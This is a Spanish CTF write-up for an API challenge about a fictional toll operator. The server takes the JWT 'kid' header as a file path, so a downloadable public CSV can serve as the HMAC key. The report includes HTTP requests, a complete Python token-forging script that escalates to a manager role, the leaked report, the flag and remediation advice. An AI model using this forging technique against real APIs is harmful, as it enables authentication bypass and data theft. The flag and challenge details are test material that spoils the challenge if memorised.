# Reto 77 · API · «Gerencia no entró: Peajes Tinamú» (46 pts) — Reporte #359

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 77 / 93 (API, 46 pts)
- **Reporte:** #359 · REPORTE ACEPTADO · BUENO (80 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 16:57:22 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** Aceptamos su reporte: el hallazgo es el correcto y los pasos llevan a la marca, con una evidencia y una remediación bien planteadas. Para que suba de nivel, agreguen el contraste de firma: muestren que al cambiar solo el rol del pase de caseta, dejando la firma original, la API responde 401 por firma no válida, además del 403 que ya incluyen.

---
# Escalación de privilegios por uso inseguro del parámetro `kid` del JWT como ruta de archivo (`publico/tarifas-2026.csv`) — Peajes Tinamú

**Flag / Código de auditoría:** `VDP{lote8_a16_do6etmycdm7nyl}`

## Resumen

La API `Peajes Tinamú · API v1` autentica las peticiones mediante tokens JWT firmados con **HS256** cuya cabecera incluye el campo `"kid": "llaves/2026-12.key"`. Al verificar un token entrante, el servidor lee directamente del sistema de archivos la ruta indicada en el parámetro `kid` controlado por el cliente (sin restringirlo a una lista blanca de identificadores de llave ni a un directorio seguro) y utiliza los bytes exactos de ese archivo como clave HMAC-SHA256.

Dado que la API expone archivos públicos descargables en `/v1/archivos/*` (por ejemplo, `publico/tarifas-2026.csv`, 206 bytes, SHA-256 `20cfe0b080b75322251cb6c425e30a3f9788b5f70556e480eca672d278446197`), cualquier usuario puede descargar `publico/tarifas-2026.csv`, firmar con esos mismos bytes un JWT HS256 con `"kid": "publico/tarifas-2026.csv"` y `"rol": "gerencia"`, y acceder a `GET /v1/reportes/cierre` obteniendo el cierre confidencial de noviembre y la marca `VDP{lote8_a16_do6etmycdm7nyl}`.

---

## Pasos para reproducir

### 1. Inspeccionar el JWT legítimo y verificar el control de acceso normal (contraste explícito)

1. **Solicitar un pase legítimo de caseta (`POST /v1/pase`):**
  ```http
  POST /v1/pase HTTP/2
  Host: d9dd09ee9b7e.vpd.do
  Content-Type: application/json
  
  {"usuario":"caseta-lagunilla","clave":"tinamu-lagunilla-2026"}
  ```

Al decodificar el JWT recibido en Base64URL:
  - **Cabecera:** `{"alg":"HS256","typ":"JWT","kid":"llaves/2026-12.key"}`
  - **Cuerpo (*payload*):** `{"sub":"caseta-lagunilla","rol":"caseta","peaje":"PT-03","iat":1798062997,"exp":1798070197}`

2. **Intentar leer el cierre de noviembre con el pase de caseta (`GET /v1/reportes/cierre`):**
  ```http
  GET /v1/reportes/cierre HTTP/2
  Host: d9dd09ee9b7e.vpd.do
  Authorization: Bearer <pase_caseta_original>
  ```

**Respuesta normal (`403 Forbidden`):**
  ```json
  {"error":{"code":403,"codigo":"otro_rol","detalle":"Este reporte es del rol «gerencia», y su pase dice «caseta»."}}
  ```

### 2. Obtener un archivo público de contenido conocido en la API

1. **Consultar `GET /v1/archivos`:** Lista tres archivos públicos bajo `publico/`:
  - `publico/tarifas-2026.csv` (`206` bytes, `sha256: 20cfe0b080b75322251cb6c425e30a3f9788b5f70556e480eca672d278446197`)
  - `publico/horarios.txt` (`251` bytes)
  - `publico/exentos.txt` (`181` bytes)

2. **Descargar `GET /v1/archivos/publico/tarifas-2026.csv`:** Se obtienen exactamente los 206 bytes del archivo cuyo SHA-256 coincide con `20cfe0b080b75322251cb6c425e30a3f9788b5f70556e480eca672d278446197`.

### 3. Firmar un JWT con `kid = "publico/tarifas-2026.csv"` y `rol = "gerencia"`

Usando los bytes exactos de `publico/tarifas-2026.csv` como secreto HMAC-SHA256 en Python:

```python
import base64, hashlib, hmac, json, time, urllib.request

BASE = "https://d9dd09ee9b7e.vpd.do"
b64e = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()

key_bytes = urllib.request.urlopen(BASE + "/v1/archivos/publico/tarifas-2026.csv").read()
now = int(time.time())
hdr = b64e(json.dumps({"alg": "HS256", "typ": "JWT", "kid": "publico/tarifas-2026.csv"}, separators=(",", ":")).encode())
pay = b64e(json.dumps({"sub": "caseta-lagunilla", "rol": "gerencia", "peaje": "PT-03", "iat": now, "exp": now + 3600}, separators=(",", ":")).encode())
sig = b64e(hmac.new(key_bytes, f"{hdr}.{pay}".encode(), hashlib.sha256).digest())
token = f"{hdr}.{pay}.{sig}"

req = urllib.request.Request(BASE + "/v1/reportes/cierre", headers={"Authorization": "Bearer " + token})
print(urllib.request.urlopen(req).read().decode())
```

### 4. Consultar `GET /v1/reportes/cierre` con el token forjado

**Petición:**

```http
GET /v1/reportes/cierre HTTP/2
Host: d9dd09ee9b7e.vpd.do
Authorization: Bearer <token_forjado_con_kid_publico_tarifas>
```

**Respuesta observada (`200 OK`):**

```json
{
  "reporte": "cierre",
  "mes": "2026-11",
  "peajes": [
    {"peaje": {"codigo": "PT-01", "nombre": "Portachuelo"}, "vehiculos": 48972, "exentos": 512, "recaudo": 615691400, "faltante": 0, "nota": "Sin novedad."},
    {"peaje": {"codigo": "PT-02", "nombre": "Puente Cañas"}, "vehiculos": 34147, "exentos": 338, "recaudo": 429106000, "faltante": 186400, "nota": "Dos turnos sin cuadrar. En revisión."},
    {"peaje": {"codigo": "PT-03", "nombre": "Lagunilla"}, "vehiculos": 26785, "exentos": 297, "recaudo": 338144300, "faltante": 0, "nota": "Sin novedad."},
    {"peaje": {"codigo": "PT-04", "nombre": "Alto del Viento"}, "vehiculos": 19134, "exentos": 204, "recaudo": 244032100, "faltante": 1248000, "nota": "Arqueo sorpresa el 9 de diciembre. No avisar a las casetas."}
  ],
  "total": {"vehiculos": 129038, "exentos": 1351, "recaudo": 1626973800, "faltante": 1434400},
  "codigo_auditoria": "VDP{lote8_a16_do6etmycdm7nyl}"
}
```

---

## Impacto

- **Evasión completa de autenticación y escalación de privilegios a `gerencia`:** cualquier atacante (incluso sin credenciales de caseta, pues `/v1/archivos` es público) puede emitir JWTs válidos con cualquier `sub` y `rol: "gerencia"` usando como clave un archivo público conocido.
- **Fuga de información financiera y operativa reservada:** permite leer el cierre mensual de todos los peajes, faltantes en caja (`PT-02`, `PT-04`) y notas confidenciales de auditoría (*«Arqueo sorpresa el 9 de diciembre. No avisar a las casetas.»*) sin dejar rastro en los registros de inicio de sesión de gerencia.

---

## Remediación sugerida

### Corrección de la causa raíz (servidor)

1. **Nunca usar el parámetro `kid` del JWT como ruta directa en el sistema de archivos:**
  - El campo `kid` debe ser un **identificador simbólico opaco** (por ejemplo, `"2026-12"`) buscado en un diccionario o mapa explícito en memoria/configuración (`LLAVES_PERMITIDAS = {"2026-12": clave_secreta_bytes}`).
  - Si el `kid` recibido no existe en la lista blanca exacta, rechazar el token inmediatamente con `401 Unauthorized`.

2. **Fijar explícitamente el algoritmo permitido (`algorithms=["HS256"]`) al verificar el JWT:**
  - Impedir que el cliente elija algoritmos como `none` o cambie entre simétrico/asimétrico.

### Controles adicionales de defensa en profundidad

1. **Aislar el directorio de llaves fuera de la raíz de la aplicación:** almacenar las llaves de firma en variables de entorno o en un gestor de secretos (o un directorio exclusivo sin acceso desde el código de archivos públicos) y validar que las rutas nunca contengan `/` ni `..`.
2. **Registro de anomalías en tokens:** alertar si se presentan tokens con `kid` desconocidos o reclamaciones `sub`/`rol` inconsistentes.

---

## Referencias

- **CWE-347:** *Improper Verification of Cryptographic Signature*
- **CWE-22:** *Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')*
- **OWASP API Security Top 10 (API2:2023):** *Broken Authentication*
